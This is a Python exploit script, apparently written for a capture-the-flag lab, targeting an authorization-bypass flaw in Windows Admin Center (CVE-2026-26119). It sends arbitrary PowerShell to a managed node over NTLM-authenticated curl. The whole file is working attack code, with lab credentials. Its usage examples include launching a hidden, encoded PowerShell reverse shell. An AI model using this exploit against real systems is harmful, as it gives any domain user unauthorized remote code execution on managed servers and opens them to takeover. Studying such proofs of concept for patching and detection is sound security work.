#!/usr/bin/env python3
"""
wac_rce.py — Windows Admin Center RCE PoC (CVE-2026-26119)

Root cause: the WAC gateway REST endpoint
    POST /api/services/WinREST/PowerShell/nodes/<node>/invokeCommand
authenticates the caller but performs NO independent authorization check.
The RBAC "this user may not manage node X" decision is enforced only in the
browser/UI layer, so ANY authenticated domain user (even one the UI denies)
can call invokeCommand directly and run PowerShell on the managed node.

This PoC authenticates with NTLM (via `curl --ntlm`, so there are no extra
Python deps) and POSTs a PowerShell command to that endpoint.

Usage:
    python3 wac_rce.py <user> <password> "<powershell-command>" \
            [--target 10.129.6.211] [--port 6600] [--node dc] [--domain danglingtree.htb]

Examples:
    # whoami sanity check
    python3 wac_rce.py anderson.w 'R3dT3am@Acc3ss#01' "whoami; hostname"

    # fire an encoded reverse shell (see §4 of the walkthrough; build revshell.b64 first)
    python3 wac_rce.py anderson.w 'R3dT3am@Acc3ss#01' \
        "Start-Process powershell -WindowStyle Hidden -ArgumentList '-nop -enc $(cat revshell.b64)'"

Note: the JSON body key below ("command") matches the published advisory PoC.
If the gateway build rejects it, try --body-key script / --body-key powerShell
(WAC builds have used different field names); the auth-bypass itself is unchanged.
"""
import argparse, json, subprocess, sys

def main():
    ap = argparse.ArgumentParser(description="WAC invokeCommand RCE (CVE-2026-26119)")
    ap.add_argument("user")
    ap.add_argument("password")
    ap.add_argument("command", help="PowerShell to run on the node")
    ap.add_argument("--target", default="10.129.6.211")
    ap.add_argument("--port", default="6600")
    ap.add_argument("--node", default="dc", help="managed node name (as shown in WAC)")
    ap.add_argument("--domain", default="danglingtree.htb")
    ap.add_argument("--body-key", default="command",
                    help='JSON field holding the script (default: command)')
    ap.add_argument("--raw", action="store_true", help="print raw HTTP response headers too")
    args = ap.parse_args()

    url = (f"https://{args.target}:{args.port}"
           f"/api/services/WinREST/PowerShell/nodes/{args.node}/invokeCommand")

    # NTLM user as DOMAIN\user so the gateway binds it to the domain
    ntlm_user = f"{args.domain}\\{args.user}"
    body = json.dumps({args.body_key: args.command})

    curl = [
        "curl", "-sk", "--ntlm",
        "-u", f"{ntlm_user}:{args.password}",
        "-H", "Content-Type: application/json",
        "-H", "X-Requested-With: XMLHttpRequest",   # WAC gateway expects this on API calls
        "--max-time", "60",
        "-X", "POST", url,
        "--data-binary", body,
    ]
    if args.raw:
        curl.insert(1, "-i")

    print(f"[*] POST {url}", file=sys.stderr)
    print(f"[*] auth : {ntlm_user}  (NTLM)", file=sys.stderr)
    print(f"[*] body : {body}", file=sys.stderr)
    try:
        out = subprocess.run(curl, capture_output=True, text=True, timeout=90)
    except FileNotFoundError:
        sys.exit("[-] curl not found on PATH")
    except subprocess.TimeoutExpired:
        sys.exit("[-] request timed out (box down or 6600 filtered?)")

    if out.stderr.strip():
        print(out.stderr, file=sys.stderr)
    print(out.stdout)

if __name__ == "__main__":
    main()
